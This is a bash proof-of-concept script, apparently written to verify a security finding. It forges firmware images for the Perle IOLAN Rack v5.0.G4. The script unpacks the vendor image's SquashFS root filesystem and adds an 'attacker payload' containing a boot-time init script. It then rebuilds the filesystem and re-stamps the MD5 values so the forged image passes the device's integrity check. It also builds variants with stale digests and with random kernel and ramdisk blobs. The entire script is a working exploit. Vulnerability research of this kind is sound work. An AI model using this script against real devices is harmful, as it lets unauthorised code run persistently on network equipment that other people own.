#!/bin/bash
# B05-21 (Perle IOLAN Rack v5.0.G4): forge unsigned firmware images from the vendor image.
#
# usage: forge.sh <vendor fit.itb> <workdir>
#
# Produces in <workdir>:
#   forged.itb             rootfs SquashFS rebuilt with poc/payload/ added, MD5 values re-stamped
#   forged_stale_md5.itb   same rootfs, original (now wrong) MD5 values left in place
#   forged_blobs.itb       kernel@1 and ramdisk@1 replaced by 64 KiB random blobs, MD5 re-stamped
# The SquashFS is rebuilt with the vendor parameters (xz, 128 KiB blocks); its digest therefore differs from
# the vendor one, which is exactly what the MD5 re-stamp takes care of.
# No key, no secret, no vendor tooling is needed: only the public MD5 algorithm.
set -euo pipefail
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
fit=$1; wd=$2
here=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$wd"
[ -e "$wd/rootfs" ] && { echo "$wd/rootfs already exists, remove it first"; exit 1; }
python3 -I "$here/fit_tool.py" extract "$fit" "$wd/parts"
unsquashfs -ll "$wd/parts/ramdisk@1" > "$wd/sqfs_list.txt" 2>/dev/null
unsquashfs -processors 4 -no-progress -no-xattrs -d "$wd/rootfs" "$wd/parts/ramdisk@1" > "$wd/unsquashfs.log" 2>&1 || rc=$?
rc=${rc:-0}; [ "$rc" = 2 ] || { echo "unsquashfs failed ($rc)"; exit 1; }   # 2 = device nodes skipped
python3 -I "$here/pseudo.py" "$wd/sqfs_list.txt" "$wd/pseudo.txt"

# attacker payload -> vendor rootfs tree
cp -a "$here/payload/." "$wd/rootfs/"
chmod 755 "$wd/rootfs/etc/init.d/S99b05_21_poc"
chmod 644 "$wd/rootfs/usr/www/root/b05_21_poc.txt"
echo "usr/www/root/b05_21_poc.txt m 0644 1006 1001" >> "$wd/pseudo.txt"
echo "etc/init.d/S99b05_21_poc m 0755 1006 1001" >> "$wd/pseudo.txt"
mksquashfs "$wd/rootfs" "$wd/ramdisk_forged.squashfs" -comp xz -b 131072 -no-fragments -no-xattrs \
           -noappend -no-progress -processors 4 -mkfs-time 1579709349 -pf "$wd/pseudo.txt" > "$wd/mksquashfs.log" 2>&1
tail -n 3 "$wd/mksquashfs.log"
ls -l "$wd/parts/ramdisk@1" "$wd/ramdisk_forged.squashfs"

set -- "/images/ramdisk@1/data=@$wd/ramdisk_forged.squashfs"
python3 -I "$here/fit_tool.py" repack "$fit" "$wd/forged.itb" --set "$1" --update-md5
python3 -I "$here/fit_tool.py" repack "$fit" "$wd/forged_stale_md5.itb" --set "$1" --keep-md5

head -c 65536 /dev/urandom > "$wd/blob_kernel"
head -c 65536 /dev/urandom > "$wd/blob_ramdisk"
python3 -I "$here/fit_tool.py" repack "$fit" "$wd/forged_blobs.itb" \
        --set "/images/kernel@1/data=@$wd/blob_kernel" --set "/images/ramdisk@1/data=@$wd/blob_ramdisk" \
        --update-md5
ls -l "$wd"/*.itb
